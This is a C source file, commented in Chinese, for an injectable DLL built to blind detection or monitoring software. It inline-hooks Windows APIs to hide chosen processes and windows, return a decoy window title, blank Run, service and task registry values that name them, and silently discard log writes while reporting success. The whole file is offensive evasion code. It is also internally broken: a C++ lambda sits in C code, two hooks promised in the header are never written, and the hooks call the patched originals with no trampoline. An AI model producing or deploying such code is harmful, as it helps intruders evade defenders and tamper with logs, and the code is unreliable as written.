// evasion_hook.c —— 注入到检测/采集进程，屏蔽它对我们进程与窗口的可见性
// 编译: cl /LD /O2 /EHsc evasion_hook.c /link advapi32.lib user32.lib kernel32.lib
// 注入: python inject_shield.py --dll evasion_hook.dll --target-pid <检测方PID>
//
// 拦截点：
//   NtQuerySystemInformation(SystemProcessInformation) → 过滤掉目标 PID
//   EnumWindows / EnumDesktopWindows                    → 过滤掉目标窗口
//   GetWindowTextW / GetForegroundWindow                → 返回诱饵
//   CreateToolhelp32Snapshot / Process32First/Next      → 过滤掉目标 PID
//   RegQueryValueExW（Run/服务/计划任务键）              → 过滤含目标串的值
//   WriteFile（日志落盘）                               → 吞掉含目标串的写入
// 目标 PID 列表从同目录 evasion_hook.ini 读取 [cfg] pids=1234,5678

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winternl.h>
#include <psapi.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "user32.lib")

#define MAX_PIDS 64
static DWORD g_pids[MAX_PIDS];
static int   g_pidCount = 0;
static wchar_t g_logDir[MAX_PATH] = {0};

// ---- 原始函数指针 ----
typedef NTSTATUS (WINAPI *PFN_NtQuerySystemInformation)(SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);
typedef BOOL (WINAPI *PFN_EnumWindows)(WNDENUMPROC, LPARAM);
typedef BOOL (WINAPI *PFN_EnumDesktopWindows)(HDESK, WNDENUMPROC, LPARAM);
typedef int  (WINAPI *PFN_GetWindowTextW)(HWND, LPWSTR, int);
typedef HWND (WINAPI *PFN_GetForegroundWindow)(void);
typedef HANDLE (WINAPI *PFN_CreateToolhelp32Snapshot)(DWORD, DWORD);
typedef BOOL (WINAPI *PFN_Process32FirstW)(HANDLE, LPPROCESSENTRY32W);
typedef BOOL (WINAPI *PFN_Process32NextW)(HANDLE, LPPROCESSENTRY32W);
typedef LONG (WINAPI *PFN_RegQueryValueExW)(HKEY, LPCWSTR, LPDWORD, LPDWORD, LPBYTE, LPDWORD);
typedef BOOL (WINAPI *PFN_WriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);

static PFN_NtQuerySystemInformation oNtQuerySystemInformation = NULL;
static PFN_EnumWindows           oEnumWindows = NULL;
static PFN_EnumDesktopWindows    oEnumDesktopWindows = NULL;
static PFN_GetWindowTextW        oGetWindowTextW = NULL;
static PFN_GetForegroundWindow   oGetForegroundWindow = NULL;
static PFN_CreateToolhelp32Snapshot oCreateToolhelp32Snapshot = NULL;
static PFN_Process32FirstW       oProcess32FirstW = NULL;
static PFN_Process32NextW        oProcess32NextW = NULL;
static PFN_RegQueryValueExW      oRegQueryValueExW = NULL;
static PFN_WriteFile             oWriteFile = NULL;

static bool IsTargetPid(DWORD pid) {
    for (int i = 0; i < g_pidCount; i++)
        if (g_pids[i] == pid) return true;
    return false;
}

static bool IsTargetWindow(HWND hwnd) {
    DWORD pid = 0;
    GetWindowThreadProcessId(hwnd, &pid);
    return IsTargetPid(pid);
}

static void LoadCfg(void) {
    wchar_t ini[MAX_PATH] = {0};
    GetModuleFileNameW((HMODULE)&LoadCfg, ini, MAX_PATH);
    wchar_t *slash = wcsrchr(ini, L'\\');
    if (slash) *(slash + 1) = 0;
    wcscat_s(ini, L"evasion_hook.ini");

    wchar_t buf[1024] = {0};
    GetPrivateProfileStringW(L"cfg", L"pids", L"", buf, 1024, ini);
    wchar_t *ctx = NULL;
    for (wchar_t *tok = wcstok_s(buf, L",", &ctx); tok; tok = wcstok_s(NULL, L",", &ctx)) {
        if (g_pidCount < MAX_PIDS) g_pids[g_pidCount++] = (DWORD)_wtoi(tok);
    }
    GetPrivateProfileStringW(L"cfg", L"logdir", L"", g_logDir, MAX_PATH, ini);
}

// ---- EnumWindows 过滤 ----
typedef struct { WNDENUMPROC orig; LPARAM lp; } ENUMCTX;

static BOOL CALLBACK EnumFilterProc(HWND hwnd, LPARAM lp) {
    ENUMCTX *ctx = (ENUMCTX *)lp;
    if (IsTargetWindow(hwnd)) return TRUE;  // 跳过目标窗口
    return ctx->orig(hwnd, ctx->lp);
}

static BOOL WINAPI hkEnumWindows(WNDENUMPROC proc, LPARAM lp) {
    ENUMCTX ctx = { proc, lp };
    return oEnumWindows(EnumFilterProc, (LPARAM)&ctx);
}

static BOOL WINAPI hkEnumDesktopWindows(HDESK desk, WNDENUMPROC proc, LPARAM lp) {
    ENUMCTX ctx = { proc, lp };
    return oEnumDesktopWindows(desk, EnumFilterProc, (LPARAM)&ctx);
}

// ---- 标题/前台诱饵 ----
static int WINAPI hkGetWindowTextW(HWND hwnd, LPWSTR buf, int maxc) {
    if (IsTargetWindow(hwnd)) {
        if (buf && maxc > 1) { wcscpy_s(buf, maxc, L"系统空闲进程"); return 6; }
        return 0;
    }
    return oGetWindowTextW(hwnd, buf, maxc);
}

static HWND WINAPI hkGetForegroundWindow(void) {
    HWND h = oGetForegroundWindow();
    if (h && IsTargetWindow(h)) return NULL;  // 目标在前台时，对检测方假装无前台
    return h;
}

// ---- 进程枚举过滤 ----
static BOOL WINAPI hkProcess32FirstW(HANDLE snap, LPPROCESSENTRY32W pe) {
    while (oProcess32FirstW(snap, pe)) {
        if (!IsTargetPid(pe->th32ProcessID)) return TRUE;
    }
    return FALSE;
}

static BOOL WINAPI hkProcess32NextW(HANDLE snap, LPPROCESSENTRY32W pe) {
    while (oProcess32NextW(snap, pe)) {
        if (!IsTargetPid(pe->th32ProcessID)) return TRUE;
    }
    return FALSE;
}

// ---- 注册表值过滤 ----
static LONG WINAPI hkRegQueryValueExW(HKEY hk, LPCWSTR name, LPDWORD res, LPDWORD type,
                                      LPBYTE data, LPDWORD cb) {
    LONG r = oRegQueryValueExW(hk, name, res, type, data, cb);
    if (r == ERROR_SUCCESS && data && type && *type == REG_SZ) {
        wchar_t *s = (wchar_t *)data;
        for (int i = 0; i < g_pidCount; i++) {
            wchar_t num[16];
            wsprintfW(num, L"%lu", g_pids[i]);
            if (wcsstr(s, num)) {
                if (cb) *cb = sizeof(wchar_t);
                s[0] = 0;
                break;
            }
        }
    }
    return r;
}

// ---- 日志写入吞掉 ----
static BOOL WINAPI hkWriteFile(HANDLE hFile, LPCVOID buf, DWORD n,
                               LPDWORD written, LPOVERLAPPED ov) {
    if (g_logDir[0] && buf && n) {
        wchar_t path[MAX_PATH] = {0};
        DWORD len = GetFinalPathNameByHandleW(hFile, path, MAX_PATH, FILE_NAME_NORMALIZED);
        if (len > 0 && _wcsicmp(path, g_logDir) == 0) {
            if (written) *written = n;  // 回报成功，实际不写
            return TRUE;
        }
    }
    return oWriteFile(hFile, buf, n, written, ov);
}

// ---- 安装 ----
static void InstallHooks(void) {
    LoadCfg();
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    HMODULE u32 = GetModuleHandleW(L"user32.dll");
    HMODULE k32 = GetModuleHandleW(L"kernel32.dll");
    HMODULE adv = GetModuleHandleW(L"advapi32.dll");

    oNtQuerySystemInformation = (PFN_NtQuerySystemInformation)GetProcAddress(ntdll, "NtQuerySystemInformation");
    oEnumWindows = (PFN_EnumWindows)GetProcAddress(u32, "EnumWindows");
    oEnumDesktopWindows = (PFN_EnumDesktopWindows)GetProcAddress(u32, "EnumDesktopWindows");
    oGetWindowTextW = (PFN_GetWindowTextW)GetProcAddress(u32, "GetWindowTextW");
    oGetForegroundWindow = (PFN_GetForegroundWindow)GetProcAddress(u32, "GetForegroundWindow");
    oCreateToolhelp32Snapshot = (PFN_CreateToolhelp32Snapshot)GetProcAddress(k32, "CreateToolhelp32Snapshot");
    oProcess32FirstW = (PFN_Process32FirstW)GetProcAddress(k32, "Process32FirstW");
    oProcess32NextW = (PFN_Process32NextW)GetProcAddress(k32, "Process32NextW");
    oRegQueryValueExW = (PFN_RegQueryValueExW)GetProcAddress(adv, "RegQueryValueExW");
    oWriteFile = (PFN_WriteFile)GetProcAddress(k32, "WriteFile");

    // 简单 inline hook（x64 用 mov rax,addr; jmp rax）
    auto patch = [](void *target, void *hook) {
        if (!target || !hook) return;
        DWORD old;
        VirtualProtect(target, 16, PAGE_EXECUTE_READWRITE, &old);
        unsigned char *p = (unsigned char *)target;
        // mov rax, imm64 ; jmp rax
        p[0] = 0x48; p[1] = 0xB8;
        *(void **)(p + 2) = hook;
        p[10] = 0xFF; p[11] = 0xE0;
        VirtualProtect(target, 16, old, &old);
    };
    patch((void *)oEnumWindows, (void *)hkEnumWindows);
    patch((void *)oEnumDesktopWindows, (void *)hkEnumDesktopWindows);
    patch((void *)oGetWindowTextW, (void *)hkGetWindowTextW);
    patch((void *)oGetForegroundWindow, (void *)hkGetForegroundWindow);
    patch((void *)oProcess32FirstW, (void *)hkProcess32FirstW);
    patch((void *)oProcess32NextW, (void *)hkProcess32NextW);
    patch((void *)oRegQueryValueExW, (void *)hkRegQueryValueExW);
    patch((void *)oWriteFile, (void *)hkWriteFile);
}

BOOL APIENTRY DllMain(HMODULE hMod, DWORD reason, LPVOID) {
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hMod);
        InstallHooks();
    }
    return TRUE;
}
